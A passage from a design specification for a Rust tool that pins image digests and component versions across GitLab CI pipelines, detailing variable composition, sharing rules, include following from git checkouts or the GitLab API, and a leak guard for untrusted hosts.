    Computed { name: &'a str, value: &'a str, via: Vec<DefId> },
}

pub struct Use<T> {
    pub kind: &'static str,
    /// The target scalar (use site).
    pub at: Site,
    /// Evaluation context for reasons and dedup ("job build", "top-level", …).
    pub context: String,
    /// `Err` = skipped at the use site (undefined, run-time, cycle, unreadable include, …).
    pub value: Result<Composed, Failed>,
    /// From `image-paths` (D65): the user declared this scalar an image.
    pub explicit: bool,
    /// Plugin data for `resolve_use` (e.g. component parts).
    pub target: T,
}

/// A composition that failed (rev. 2). `defs` = every definition it read, before and after
/// the failing part; the use still blocks them (§5.6 rule 2b, VD37).
pub struct Failed { pub reason: String, pub defs: BTreeSet<DefId> }

/// Where a group's pin is written (rev. 2, §5.5, VD33): the policy design's `where` value.
pub enum Class { Literal, Variable, VariablePart }

pub struct Occurrence {
    pub def: DefId,
    pub at: Site,
    /// For the reason: "script", "rules", "key build.variables.PUSH_ARGS",
    /// "forwarded to a downstream pipeline", "kind service (disabled)", "ignored", …
    pub what: String,
}

pub struct Project<T> {
    pub defs: Vec<Definition>,
    pub uses: Vec<Use<T>>,
    /// Transitive: an occurrence of `IMG` whose value reads `$TAG` is also one of `TAG`.
    pub occurrences: Vec<Occurrence>,
    /// Per-file target sites this pass took over: their per-file targets are dropped.
    pub claimed: BTreeSet<(FileId, usize /* span.start */)>,
}

/// What `resolve_use` decides, in composed-text coordinates.
pub struct Plan {
    pub status: Status,
    pub reason: Option<String>,
    /// Non-overlapping; each must route through `Composed::splice`.
    pub edits: Vec<TextEdit>,
    /// `␣␣# {comment}` after the edited scalar's line (components, includes).
    pub comment: Option<String>,
}
pub struct TextEdit { pub range: Range<usize>, pub with: String }
```

The core helpers for images live in `pin_core::oci` (feature `oci`):
`plan_image(ctx, text: &str) -> Plan` = `ImageRef::parse` + `decide_image` (unchanged), mapped
to text edits. A pin with no digest inserts `@<d>` at `len`. A re-pin replaces the
`sha256:<hex>` range after the last `@`. An update replaces the tag range (after the last `:`
that follows the last `/`, up to `@` or the end) and inserts or replaces the digest. The tag
range must lie in the tail leaf, or the update is not offered and the reference is pinned
only (VD13).

### 5.3 Plugin contract additions (`pin_core::plugin`)

```rust
pub trait Plugin: PluginMeta {
    // unchanged: type Target; scan; scan_selected; ignore_key; resolve
    // rev. 2: `project_env` removed (no process env reaches the pass, VD22).
    /// External files the pipelines in `files` include, as far as the files read so far show
    /// (pure). The follow phase (§5.4) fetches them and asks again until nothing new appears.
    fn externals(&self, files: &dyn ProjectFiles, env: &ProjectEnv) -> Vec<Want> { vec![] }
    /// The project pass. Pure over `files`. `None` = per-file only (today's behaviour).
    fn project(&self, files: &dyn ProjectFiles, env: &ProjectEnv, sel: &Selection)
        -> Option<Project<Self::Target>> { None }
    /// Policy for one group (called once per edit site), via `Ctx` only (D38). Called
    /// only when `project` returned `Some`; the default is
    /// `unresolved (internal: no project policy)`.
    async fn resolve_use(&self, ctx: &Ctx, u: &Use<Self::Target>, text: &str) -> Plan;
    /// rev. 3: where resolving `text` would send requests (P §8.3 `Location`: registry host +
    /// repository for images, GitLab host + project for components and project includes),
    /// pure. `None` = no location can be derived (the leak guard then treats it as untrusted).
    fn location(&self, u: &Use<Self::Target>, text: &str) -> Option<Location>;
}

pub struct ProjectFile {
    pub id: FileId,
    /// Relative to the git root, `/`-joined (what `include:local` names).
    pub rel: String,
    /// Shown in rows and reasons (relative to the cwd, `walk::shown`).
    pub display: String,
    /// Routed to this plugin in this run (may be written); `false` = context file.
    pub in_run: bool,
    /// rev. 2: `Some` = a followed external file (`in_run` is `false`; `display` is its label).
    pub external: Option<External>,
    pub text: Result<Arc<str>, String>,
}

/// rev. 2: one external include to read; the first alternative that can be read wins
/// (a component: `templates/<name>.yml`, then `templates/<name>/template.yml`).
/// rev. 3: also a downstream pipeline's `.gitlab-ci.yml` (§6.3).
pub struct Want { pub label: String, pub alternatives: Vec<External> }

#[derive(Clone, Debug, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum External {
    /// A file of a GitLab project: `include:project`, a component template, a local
    /// include inside a followed project file, or (rev. 3) a downstream pipeline's root file.
    /// `git_ref: None` = the default branch.
    Project { host: String, project: String, git_ref: Option<String>, file: String },
    // rev. 3: `Remote` (`include:remote`) and `Template` (`include:template`) are removed;
    // such includes are not followed in this version (VD51, §17).
}

/// The run's files plus on-demand reads of other repository files.
pub trait ProjectFiles {
    fn run_files(&self) -> &[ProjectFile];
    /// A repository file by `rel` (read once, cached). Refuses paths that leave the git
    /// root (`..`, absolute, symlink target outside).
    fn get(&self, rel: &str) -> Option<&ProjectFile>;
    /// Repository files matching a GitLab include glob (`*`, `**`), honouring `.gitignore`.
    fn glob(&self, pattern: &str) -> Vec<String>;
    /// rev. 2: a followed file. `None` = not fetched yet (the plugin lists it in `externals`);
    /// `Some` with `text: Err` = it could not be read.
    fn external(&self, e: &External) -> Option<&ProjectFile>;
}

pub struct ProjectEnv {
    pub git_root: PathBuf,
    /// The run's primary GitLab host `host[:port]` (D40), and whether a source other than
    /// the built-in default `gitlab.com` set it.
    pub gitlab_primary: String,
    pub gitlab_explicit: bool,
    /// The resolve set {primary} ∪ `gitlab-hosts`, each `host[:port]` (D40).
    pub gitlab_hosts: BTreeSet<String>,
    /// `remote "origin"` of the git root, userinfo dropped; `None` = absent/unparseable.
    pub origin: Option<Remote>,
    /// rev. 2: `[plugins.gitlab-ci] follow` (P §9.6: on).
    pub follow: bool,
    /// rev. 2: project path → source, in VD39's order: `[plugins.gitlab-ci.sources]` entries
    /// (rev. 3: local paths only from the global or a trusted group layer, VD48), then the
    /// run's repositories by their origin, then (rev. 3) the checkouts directly below
    /// `group_dirs` (P §9.2) by their origin; this repository included.
    pub sources: BTreeMap<String, Source>,
    /// rev. 3: P §9.2, trusted group folders only (P §6.1); empty in CI unless
    /// `group-config-in-ci` (PD33).
    pub group_dirs: Vec<PathBuf>,
}
pub struct Remote { pub host: String, pub path: String } // path without leading `/`, `.git`
pub enum Source {
    /// rev. 3: a git checkout, read at the include's ref from its object database (VD40,
    /// VD50), never from the working tree (VD57). It qualifies only if its origin path is
    /// the project (and, when `host` is `Some`, its origin host is the include's host) and it
    /// is owned by the current user or lies in a `trusted-groups` folder (VD48, VD49).
    /// `host: None` for a `sources` path.
    Local { dir: PathBuf, host: Option<String> },
    /// A `sources` URL: the project `project` on `host` (a resolve-set host, VD44).
    GitLab { host: String, project: String },
}
```

`pin_core::git::read_at(dir, git_ref: Option<&str>, path) -> Result<(ObjectId, Arc<str>),
GitReadError>` (rev. 3) is the only `gix` user: `gix::open(dir)` (exactly that directory),
the ref order of VD50, `peel_to_commit`, `commit.tree().lookup_entry_by_path(path)`; a tree
entry that is not a regular blob (a symlink, a submodule) is refused. `GitReadError`
distinguishes *not found* (try the next source) from *unusable* (reftable, SHA-256, missing
object: next source and a `verbose` note).

`DynPlugin` gets the object-safe counterparts. `pin_core::git::origin(root) -> Option<Remote>`
parses `.git` (a directory, or a `gitdir:` file followed through `commondir`) and
`[remote "origin"] url`. It handles `https://[user@]host[:port]/path(.git)`,
`ssh://[user@]host[:port]/path`, and scp-like `user@host:path`. The port of an ssh URL is
discarded (VD24).

### 5.4 The project pass (replaces the per-file loop of `run`, spec §6.3)

`pin_core::run::run_project(routes, ctx, o, envs, files) -> Report`. One pass per (project,
plugin): projects in P §5.9's order, and inside a project the plugins in route order (rev. 3,
L2; rev. 2 said the reverse). A project is a git
repository as the policy design defines it (P §5); the run's files are
partitioned by it, and each project gets its own `ProjectEnv`, roots and variable scope.
Variables never cross projects; a project's files may still be another project's followed
source (§6.1).

1. **Read**: each routed file is read once per run (VD43); every pass that needs a file sees
   the text of that one read, never another pass's writes. Failure → `FileError::Read`, exit
   2, as today.
2. **Scan**: per-file `scan_selected` as today. Failure → `FileError::Parse`, exit 2.
2b. **Follow** (rev. 2) when `follow` is on: loop { `wants` = `externals(files, env)` not yet
   fetched, for pipelines with at least one target use containing `$` (rev. 3, VD55); none →
   stop; fetch each want's first readable alternative from VD39's source order }.
   `Source::Local` (rev. 3) reads `<file>` at the want's ref through `git::read_at` (VD40,
   VD50); *not found* or *unusable* → the next source. `Source::GitLab` and the API fallback
   use `Ctx::gitlab_file(host, project, ref, file)` (new, memoised per run; Files API
   `GET /projects/:id/repository/files/:path/raw?ref=<ref or HEAD>`; credential rules D31,
   D37, D45 and the resolve-set host gate unchanged). Each result becomes a `ProjectFile`
   with `external` set; a text over the budget (VD54) is a failure. A failure sets
   `text: Err(msg)` and emits a `follow` warning once per (label, message) (P §10; rev. 3,
   L3: `file` = the label, no line). A 401/403/404 from a host whose credentials are not
   bound adds the D45 hint (`bind it in <global config path>`) and, with `CI_JOB_TOKEN`, the
   hint `the job token reads only public, internal or allowlisted projects` (rev. 3, M9).
   At most 150 external files per pass (VD45). Fetches run at most `o.concurrency` at a time.
   Then `project(files, env, sel)` when the plugin has one (rev. 3: whatever the variable
   classes, VD34). Per-file targets whose site is in `claimed` are dropped. Every per-file
   target whose value contains `$` must be claimed (an invariant, tested); `%NAME%` stays a
   per-file `unparseable reference` as today.
3. **Group** (pure): drop uses of disabled kinds and uses whose ignore key matches; both kinds
   of dropped use become occurrences (VD9, VD10). Each `Ok` use goes to the group of its
   tail leaf's site and gets the group's class (§5.5). (rev. 3, M4) Only then is each use of
   a group decided by the rule table (P §8.5) with (kind, the group's class, whose). A group
   whose uses are all `off` gets one `skipped (pinning off by <rule>)` row at its edit site
   and is not looked up; its uses are occurrences for every other group they read (VD35).
   In a group with `off` and other uses, each `off` use is an occurrence (VD35). A use whose
   tail is `Computed` is marked skipped (`the reference ends in $X (computed; nothing to
   edit)`), and so is a use whose tail definition is `frozen` (the frozen reason).
   `Err(Failed)` uses keep their `defs` (VD37).
4. **Share check** (pure, §5.6) per group, producing `unresolved` or `skipped` rows without a
   resolver call. Rule 1 runs before every skip, including the marks of step 3 (VD38).
4b. **Leak guard** (rev. 3, VD47) per surviving group, last of the checks: the representative
   is the first use (file order, then line) whose composed text holds no followed text. If
   every use holds followed text, the representative is the first use, and the group is
   looked up only if `Ctx::trusted_destination(&location)` (P §11.3) holds for its
   `location()`, or `send-followed-text` is on; else it is
   `skipped (text from <label> would be sent to <host>, which is not a trusted registry (leak guard))`,
   `<label>` = the first followed file the text comes from, `<host>` = the location's host
   (`an unknown host` when `location()` is `None`).
5. **Resolve**: one `resolve_use` per surviving group with its representative's text (step
   4b), plus today's `resolve` for the unclaimed per-file targets, at most `o.concurrency` in
   flight across the whole plugin (VD15). The memo (§6.7 of the spec) is unchanged.
6. **Route**: the `Plan.edits` of the representative go through `Composed::splice`. Every use
   of the group must route to the same splices; otherwise the group is
   `unresolved (internal: uses route differently)`. A `Plan.comment` uses today's
   `trailing_comment` on the edited scalar's line. If `!comment_ok`, the group is
   `skipped (no safe place for comment)`, as today.
7. **Post-check** (simulate, then verify; VD16): apply all planned splices to in-memory
   copies, re-run `project()` over them, and require (a) every use of an edited group
   composes to its planned new text, and (b) every other use's composed text is unchanged. A
   group that fails becomes `unresolved (internal: edit changes another reference)` and loses
   its edits. One more round follows. If that fails too, no project edit of the plugin is
   written and every edited group gets that reason.
8. **Write**: per run file, merge the per-file findings' splices with the group splices, run
   today's `mark_overlaps` across both, `coalesce_comments`, and write once unless
   `dry_run`/`check`. Context files and followed files are never written.
9. **Rows**: per-file findings as today. One row per group at its edit site (§8). One row per
   distinct (use site, reason) for skipped uses. Rows sit in run files only: a group whose
   edit site is in a context file is reported at its first use site in the run (§7); a
   group or skipped use with no site in the run gives no row, just as a context file's
   per-file targets give none. Order: route order of the file, then line, then column.

The post-check runs `project()` over an overlay of `ProjectFiles` that serves the edited
texts.

A write failure behaves as today: the file's rows are replaced by its error entry.

### 5.5 Edit sites: where the pin goes

The pin goes to the scalar that holds the reference's **last character**, because every pin
form appends to the end (`@sha256:<d>`) or replaces the end (re-pin, component version):

| Use | Composed parts | Tail leaf → edit site | Written |
|---|---|---|---|
| `image: $GO_IMAGE` | Var(GO_IMAGE)[Literal] | `GO_IMAGE` value | `GO_IMAGE: registry.example.com/teamc-docker-virtual/golang:1.26@sha256:<d>` |
| `image: registry.example.com/teama-docker-dev-local/app:$TAG` | Literal, Var(TAG)[Literal] | `TAG` value | `TAG: "1.2.0@sha256:<d>"` |
| `image: $REG/app:1.2` | Var(REG), Literal | use site | `image: $REG/app:1.2@sha256:<d>` (`REG` untouched) |
| `image: $IMG`, `IMG: "$REG/app:$TAG"` | Var(IMG)[Var(REG), Literal, Var(TAG)] | `TAG` value | `TAG: "1.2.0@sha256:<d>"` |
| `include: - component: $CI_SERVER_FQDN/g/p/name@1.2.0` | Computed, Literal | use site | `…/name@<sha40>  # 1.2.0` |
| `include: {project: $CI_PROJECT_NAMESPACE/shared, ref: v1.2.3}` | Computed, Literal(`/shared`), Computed(`@`), Literal(ref) | `ref` scalar | `ref: <sha40>  # v1.2.3` |
| `image: reg/x:$CI_COMMIT_TAG` | Literal, Var→run-time | — | `skipped ($CI_COMMIT_TAG is set at run time)` |

When a group's composed text is exactly the whole value of its edit site (for example
`image: $GO_IMAGE`), the core plans it with today's `pin_inline_image` on that scalar. The
quoting, `splice_value` and `splice_update` behaviour is then byte-for-byte today's
(VD14). A reference without variables is a group with one literal use, and it goes through
today's per-file path unchanged (VG4).

**Class** (rev. 2, VD33). Each group's edit site has a class, which is the `where` value the
policy design's rule table matches (P §8.2):

- `literal`: the tail leaf is in the use site's own scalar (`via` is empty): `$REG/app:1.2`,
  the component, the `ref` scalar in the table above.
- `variable`: the tail leaf is in a definition D (the innermost of `via`) whose composed value
  is the whole composed reference: `GO_IMAGE` above; also `IMG: "$REG/app:1.2"` read by
  `image: $IMG`, and `B` in `A: $B`, `B: reg/x:1`.
- `variable-part`: D holds only part of the reference: both `TAG` rows above.

Why the class matters: a reader that only uses the environment (§5.6, R9) gets, from a
`variable` definition, a valid reference to the same artifact; from a `variable-part`
definition it gets a version string with a digest appended, which breaks a pushed tag or a
`--build-arg`.

### 5.6 Sharing rules: two references, one definition

**The reader rule** (rev. 3, VD53; *owner*, round 4). This is the one statement of when a
definition D may be written; the rules below implement it, and the README repeats it:

> D is written only if **every read of D is a pull of the same artifact**. A read is any
> `$D` in the project's pipelines, in the files they follow (includes, §6.1) and in the
> downstream pipelines they trigger (§6.3). A pull of a **different** artifact makes D a
> conflict (`unresolved`). **Any other read** (a push target, a `script:`/`args` reader, a
> rule, a definition read outside a pulled reference, a use turned `off`, a forward into a
> pipeline that cannot be read) blocks D (`skipped`). Where the read sits does not matter: a
> downstream `image: app:$APP_VERSION` of the same artifact is a pull like a local one.

Let G be a group with edit site E. If E is a definition D, let Reach(D) be every use whose
`Composed::defs` contains D, plus every occurrence of D. Rules, in order:

1. **Same artifact.** All uses in Reach(D) must compose to the **same artifact**. For images
   that means equal `ImageRef` host, `api_repo`, tag and digest, so `alpine:3.20` and
   `docker.io/library/alpine:3.20` are one artifact. For components it means equal host,
   project, name and version. They must also have D as their tail. Otherwise, one row at D:
   `unresolved ($NAME is used for different artifacts: <ref> (f:l), <ref> (f:l)[, … +n])`.
   Nothing is written to D. Uses whose edit site is elsewhere (for example a use that reads D
   in the middle of a reference and ends in a use-site literal) form their own groups and are
   unaffected (*owner*: "error row for that variable, rest continues").
2. **No other reader.** If an occurrence reaches D: `skipped ($NAME is also used at f:l
   (<what>))`, naming the first occurrence in file order. Exception: if a use in G is
   `explicit` (an `image-paths` entry names D's scalar), the user declared the scalar an image
   and non-image occurrences do not block it (VD11). Rule 1 still applies.
   **Definitions that read D** (rev. 2, VD36). A definition E whose value reads `$D` is part
   of the same reference when E has at least one reader and every reader of E is a target
   use; those uses reach D through `Composed::defs`, so rule 1 checks them (S10). Otherwise E
   is an occurrence of D with `<what>` = `$E`: E is read by a non-target (`PUSH_ARGS` read by
   `script:`, S18), or by nothing in the CI files, which means it is read through the
   environment (`$E, read only through the environment`, S19; for example a testcontainers
   `TESTCONTAINERS_HUB_IMAGE_NAME_PREFIX`, Ex8). Occurrences of E are occurrences of D, as
   before.
2b. **Uses that cannot be composed** (rev. 2, VD37). A use whose value is `Err(Failed)` and
   whose `Failed.defs` contains D blocks D: `skipped ($NAME is also used at f:l, which cannot
   be resolved (<reason>))` (S20). Rule 1 does not compare it (it has no artifact).
3. Same artifact and same tail at several places: one group, one decision, one row, every
   use site listed (*owner*: "pinned once").
4. If E is a use-site literal, rule 2 does not apply, because only that use site reads E.
   Rule 1 still applies across the jobs the site is evaluated in. A template
   `image: …/app:$TAG-alpine` that two jobs extend with different `TAG` cannot hold two
   digests: `unresolved (resolves to different artifacts per job: <ref> (job a), <ref>
   (job b))` at the use site.
5. Overlap: groups have distinct edit sites by construction. A splice overlap that is still
   left (a per-file target inside a definition scalar that was not claimed) uses today's rule:
   both `unresolved (internal: overlapping edits)`.
6. **Order of outcomes** (rev. 2, *orchestrator*, VD38; rev. 3). Per group: a group whose
   uses are all `off` → `skipped (pinning off by <rule>)` and nothing else (§5.4 step 3);
   then rule 1 (`unresolved`); only then the skips: the edit site is in a context or followed
   file (§7), a frozen or computed tail, rule 2b, rule 2 (an `off` use of the same group is
   named as `(pinning off by <rule>)`), differing category styles (VD35); last the leak guard
   (VD47), so a guard skip appears only for a group that would otherwise be looked up. A
   conflict is never hidden by a skip (S25). Uses already skipped at composition (undefined,
   run-time, unreadable include) form no group.

A definition that is no group's edit site is never checked and never written. A registry
prefix `REG` shared by `$REG/python:3.12` and `$REG/node:20` is fine: both pins go to the
use-site literals.

Why occurrences block: Ex1's `APP_VERSION` feeds a pulled image and a tag that is built and
pushed (`"$APP_VERSION-$CI_COMMIT_TAG"`). A digest in `APP_VERSION` would corrupt the pushed
tag. The core cannot tell a harmless reader from a harmful one, so any reader that is not the
same pulled artifact blocks (VD8). This rule also keeps push targets safe: they are never
targets, and a variable that feeds one is never written.

What the rule cannot see (rev. 2): readers outside the files. `make release`, `./build.sh`,
`docker build --build-arg TAG` or testcontainers read a variable from the job environment
without naming it in the CI files. A definition that reads `$D` and is read by nothing in the
files is treated as such a reader (VD36). A direct env-only read of `TAG` itself is invisible.
The `variable-part` class carries this risk and is on by default (*owner*, round 2b); the README
states the caveat and says to switch `variable-part` off where scripts read partial values from
the environment (§12 R9).

### 5.7 `--check`, `--update`, release age, memo

- `--check` / `--dry-run`: the whole pass runs, cross-file edits included, and nothing is
  written. With `--check`, exit 1 if any row is `pinned` or `updated`, as today.
- `--update` is decided on the composed reference by `decide_image`, unchanged. The tag edit
  lands in the tail leaf, the same definition as the digest (§5.2, VD13). An already pinned
  reference is only re-pinned, as today.
- Release age (spec §6.8) is unchanged. The guard sees the composed `ImageRef`, so
  `release age unknown (…)` and `release age: no candidate ≥ Nd` appear on the group row.
- Memo: no new memo. One group means one decision. Two groups with equal artifacts, such as
  `$A` and `$B` both resolving to `alpine:3.20`, share the memoised digest, so a run never
  writes two different digests for one tag.

### 5.8 YAML tree (`pin_core::yaml`, spec §6.9)

`yaml::scan` stays as it is (discovery parity is untouched). A new
`yaml::tree(text) -> Result<Vec<Doc>, ScanError>` is built from the same parser events and
offset tables. It gives mappings (keys with spans, in order), sequences and scalars
(`ScalarRef`), and adds three things `scan` lacks:

- **collection anchors** (`&x` on a mapping or sequence) and their aliases;
- **merge keys** `<<: *x` / `<<: [*x, *y]` kept as such, resolved by the consumer;
- the **arguments of `!reference [a, b, c]`** (today's `Tagged` subtree is skipped).

Aliased content keeps its original sites (the anchor's bytes), so an edit through an alias
lands at the anchor (VD25).

---

## 6. GitLab semantics as modelled (pin-gitlab-ci)

New module `pin_gitlab_ci::pipeline` (files, merge, structure) and `::vars` (scopes,
expansion, predefined). Both are pure.

### 6.1 Pipelines and their files

- **Roots** (rev. 2, VD4; Q5 closed). Let G be the local-include graph over the walked files
  and every repository file reached from them or from `.gitlab-ci.yml` (`include:local`
  edges; `trigger: include: local:` edges are not in G). The roots are:
  `<git root>/.gitlab-ci.yml` when it exists, whether or not it was walked (VD3); each
  `trigger: include: local:` target (a child pipeline); each walked file with no incoming
  edge in G, an **orphan** (component templates, CI libraries, samples; §7). Walked files that
  only include each other, in a cycle no root reaches, get their lowest path as a root. There
  is no key for a custom CI config path (*owner*: `files` already declares CI files, D60).
- **Header.** If the first document has only the key `spec`, the configuration is the second
  document. Otherwise it is the first. Other documents add nothing to the model; per-file
  discovery is unchanged.
- **Local includes.** `include: 'p'`, `include: ['p', …]`, `include: [{local: p}]`, nested
  any depth, with `/`-relative or relative paths against the git root, and globs
  `*`/`**` through `ProjectFiles::glob`. An include path that holds a variable is expanded
  with the include rules (§6.6). If it still does not resolve, it is **unfollowable**.
- **Unreadable include** (rev. 2, VD5). A local file that is missing, unreadable,
  unparseable or has an unresolved path; an external include that cannot be read; an external
  include that is not followed (`follow = false`, VD41; rev. 3: a `remote:` or `template:`
  include, VD51). The pipeline is incomplete, and the unseen file may define or read any
  name, so each variable use of the pipeline is skipped:
  `include <f> cannot be followed (<msg>)` (local), `include <label> could not be read
  (<msg>)` (external), `include <label> is not followed (follow = false)`,
  `include <label> is not followed in this version` (rev. 3). References without variables are
  unaffected, and so (rev. 3, M2) are uses in include entries (a component, a project +
  `ref`): they read only computed `CI_*` values (§6.6), which no include can change. A read
  failure and a not-followed `remote:`/`template:` are `follow` warnings (P §10: shown from
  `default` up, once per include); `follow = false` is a `verbose` note.
- **Conditional include** (`rules:` on a local or external entry): its definitions are frozen
  with `$X is defined in a conditionally included file (<f>)` (VD6). Its readers count.
- **External includes are followed** (rev. 2, *owner* Q1; VD7, VD39–VD46; rev. 3). When
  `follow` is on (P §9.6: on), `project` and `component` includes are read as context and
  merged exactly like local includes (merge order below; anchors stay per file): their
  definitions, jobs, uses and occurrences count. They are never written and never get rows;
  their sites appear only in `uses` and reasons, under a label `<project>[@<ref>]:<file>`
  (VD42). Their own entries are still targets in the file that writes them (component,
  project+ref). Text they contribute to a use is followed text (VD47). What is read:
  - `project: P` (`ref: R` optional, `file: F` a string or a list): F of P at R; without R,
    the default branch (`ref=HEAD` for the API, `refs/remotes/origin/HEAD` locally).
  - `component: H/P/N@V`: `templates/N.yml`, else `templates/N/template.yml`, of P at ref V
    (a tag or SHA). A version the CI/CD catalog resolves (`~latest`, partial `1`, `1.2`;
    today's `is_catalog_managed`) is not a ref: unreadable (VD46, rev. 3).
  - `remote: U` and `template: T` (rev. 3, VD51): **not followed in this version** (§17);
    the include is treated as unreadable with the reason `is not followed in this version`.
  - Inside a followed project or component file, `include:local` names a file of that
    project at the same ref (research §3), fetched the same way.
  - **Sources**, first match wins (VD39, rev. 3): (1) a `[plugins.gitlab-ci.sources]` entry
    for P (§9): a URL from any file layer; a local path only from the global or a trusted
    group config (VD48); (2) a repository of this run whose origin is P on the include's host,
    this repository included; (3) (rev. 3, M1) a git checkout directly below one of the
    project's `group_dirs` (P §9.2: trusted group folders only, none in CI by default) whose
    origin is P on the include's host; (4) the GitLab API on the include's host. That host is
    the server of §6.5 for `project:`, and the reference's host for a component; it must be
    in the resolve set, as for C3. An unknown host makes the include unreadable (`<why>` of
    §6.5) unless a `sources` entry maps P.
  - **A local source qualifies** (rev. 3, VD48, VD49) only if it is a git checkout (a `.git`
    entry, as P §5.1) whose parsed origin path is P (and whose origin host is the include's
    host, for (2) and (3)), and it is owned by the current user (`symlink_metadata` of the
    directory and of its `.git`, uid = euid) or lies inside a `trusted-groups` folder (as
    git's `safe.directory`). A `sources` path that fails this gives a warning
    (`sources entry <P>: <dir> is not a checkout of <P>` / `… is owned by another user`) and
    the next source is tried; an automatic candidate that fails is passed over silently,
    except a foreign-owned one (warning, class `trust`).
  - **A local source is read at the include's ref** (rev. 3, VD40, VD50) from its git
    objects: `refs/tags/R`, then `refs/remotes/origin/R`, then `refs/heads/R`, then R as a
    full 40-hex SHA; no `ref` → `refs/remotes/origin/HEAD`. No revspecs (`main~1`). Not
    found, a reftable ref store (`extensions.refStorage`), a SHA-256 repository or a missing
    object (partial clone) → the next source. The working tree is never read (VD57). The
    `verbose` note names the directory, the ref that matched and the commit.
- **Merge order** (research §2, [DOC H]): each include is merged after its own nested
  includes. Later includes win. The root is merged last and wins. Mappings deep-merge key by
  key at any depth; sequences and scalars are replaced. A file included twice: the last wins.
  The merged tree keeps the `Site` of every scalar.

### 6.2 Structure

- **Anchors, aliases, merge keys**: per file, resolved by the tree (§5.8). Anchors do not cross
  files (research §1).
- **`extends`** (single or list): after the merge, bases are deep-merged in order and the job
  wins (research §1). `variables: null` in the extending job drops the inherited variables.
  An unknown base, a cycle, or depth > 11 → every variable use in that job is skipped with
  `extends: <msg>`.
- **`!reference [.job, key, …]`**: after `extends`, against the merged tree, nesting ≤ 10.
  The value keeps the referenced scalar's site. An unknown path → `!reference: <path> not
  found` for uses that need it.
- **`default:`** (and top-level `image:`/`services:`, which are deprecated globals): the
  default is effective in every job that lacks the key and does not exclude it with
  `inherit:default`. `default:` cannot hold `variables` (research §1).
- **Jobs** = top-level mappings that are not keywords and not hidden (`.x`). Hidden jobs and
  templates are evaluated where they are used (`extends`, `!reference`, aliases).
- **Use sites effective in no job**, such as a hidden job nobody extends (a library template)
  or a shadowed definition: evaluated once in **their own scope**, which is the global
  variables plus the variables of the mapping the site is in (VD12). Library templates can
  then be pinned.

### 6.3 Scopes and precedence

For each job, the effective map name → binding is built from lowest to highest priority
(research §6, propagation):

1. computed predefined `CI_*` (§6.5);
2. top-level `variables:` after the merge. `inherit:variables: false` drops all of them, and
   a list keeps only the listed names;
3. job `variables:` after `extends`/`!reference` (job wins by key);
4. names set by `workflow:rules:variables` or by any `rules:variables` of the job are
   **conditional**: a use that reads them is skipped (VD17);
5. `parallel:matrix` names: a use that reads one is skipped, because one site would need
   several values (VD18).

A definition whose value cannot be read as GitLab reads it (a typed plain scalar, VD28; a
null, list or map; `expand: false` with `$`) skips every use that reads it, not only the
uses that would edit it.

Settings, pipeline, trigger and dotenv variables rank above all of these, and the tool cannot
see them. This is a standing caveat (§12 R2). A YAML definition of a predefined name (for
example `variables: CI_REGISTRY: …`) wins over the computed value, as in GitLab.

Child pipelines (`trigger: include:`): a parent's top-level variables and the trigger job's
variables are forwarded by default (`trigger:forward:yaml_variables`). A trigger job therefore
counts as an occurrence of every variable it forwards, so a parent definition is not written
blindly. In the child root, a name the parent forwards is skipped with `$X is forwarded from
the parent pipeline (not modelled)` (VD19; unchanged in rev. 3, §17).

**Downstream pipelines** (rev. 3, *owner* round 4, VD52). A job with `trigger: project: X`
(a string, or `trigger: {project: X, branch: B, …}`) starts X's pipeline and, unless
`forward: {yaml_variables: false}`, passes the trigger job's effective YAML variables
(top-level and job, after `inherit`) to it, where they rank above X's own YAML variables.
When `follow` is on, the trigger job forwards at least one name and the pipeline has a target
use containing `$` (VD55), X's root file is followed like an include: `.gitlab-ci.yml` of X
at B, else at the default branch, from the sources of §6.1, label `X[@B]:.gitlab-ci.yml`,
with its own includes. X's pipeline is evaluated as its own pipeline plus one scope above
all of its variables: each forwarded name bound to the trigger job's binding (a `Part::Var`
of the parent's definition). Then the reader rule (§5.6) applies unchanged:

- a target use in X that reads a forwarded name is a use of the parent's definition: it
  joins the parent's group (same artifact: fine, its site is listed in `uses`; another
  artifact: rule 1); its own literal text is followed text (VD47);
- any other read of a forwarded name in X (`script:`, a push target, a definition read
  outside a pulled reference, a further `trigger:`) is an occurrence (rule 2);
- X's uses that read no forwarded name are X's business: no group, no row here.

Limits (designer's call, VD52): depth 1 (a trigger inside X that forwards a name is an
occurrence, not followed); X's CI file is assumed at `.gitlab-ci.yml` (a custom path is a
project setting the tool cannot see; README); a `$` in `project:` or `branch:` makes X
unreadable. When X cannot be read, is not followed (`follow = false`) or is over the limit
(VD45), the trigger job is an occurrence of each forwarded name as in VD19, with `<what>` =
`forwarded to downstream X, which could not be read` (and a `follow` warning) or `forwarded
to downstream X (follow = false)` (a `verbose` note).

### 6.4 Expansion syntax per sink

| Sink | Expanded by | Syntax recognised | Undefined | Step-1 handling |
|---|---|---|---|---|
| `image`, `image:name`, `services[]`, `services[].name` | Runner, `os.Expand` (research §5) | `$NAME`, `${NAME}` (`NAME` = `[A-Za-z0-9_]+`) | empty | compose. Undefined → skip (never "empty") |
| `variables:` values | GitLab, recursive (tsort), then Runner | `$NAME`, `${NAME}`, `%NAME%` | kept, then empty | compose recursively. Cycle → skip. `expand: false` → literal |
| `include:` entry strings | GitLab, one pass, predefined + settings only | `$NAME`, `${NAME}`, `%NAME%` | empty | computed `CI_*` only (§6.6) |
| `image-paths` targets (D65) | depends on the consumer | as `image` | — | job scope if inside a job; else global scope (include inputs land in jobs of the component, whose `$[[ inputs ]]` are step 2). Under a `spec:` header: step 2 |
| anything else (`script`, `rules`, `tags`, inputs, …) | various | `$NAME`, `${NAME}`, `%NAME%` | — | **occurrences** only (§5.6) |

Not modelled, so the use is skipped: `${NAME:-x}`, `${NAME#…}` and anything else in `${…}`
that is not a bare name (`unsupported expansion ${…}`); `$$` (`$$ escape (not modelled)`);
`$[[ … ]]` (`$[[ … ]] interpolation (step 2)`). A `%NAME%` inside an `image` is plain text for
the Runner, so the reference stays `unparseable reference`, as today.

### 6.5 Predefined variables computed offline (VD21–VD23)

One source (rev. 2, *orchestrator*, VD22): every value is **derived**. The CI job env is not
read for them, so a CI run and a local run of the same checkout and configuration agree; a
value a local run cannot compute is unknown in CI too. (Rev. 1 copied allowlisted names from
the job env when `GITLAB_CI=true`; that source is removed.)

Server values come from the entry of the resolve set (`gitlab_hosts`, `host[:port]`) whose
host equals `origin.host`. Without such an entry they come from the primary, but only if
`gitlab_explicit`. Otherwise they are unknown: the tool never assumes `gitlab.com` for a
repository whose remote is elsewhere (VD23). Project values come from `origin.path` only when
`origin.host` matches the chosen server entry. The primary still follows the host chain (D40),
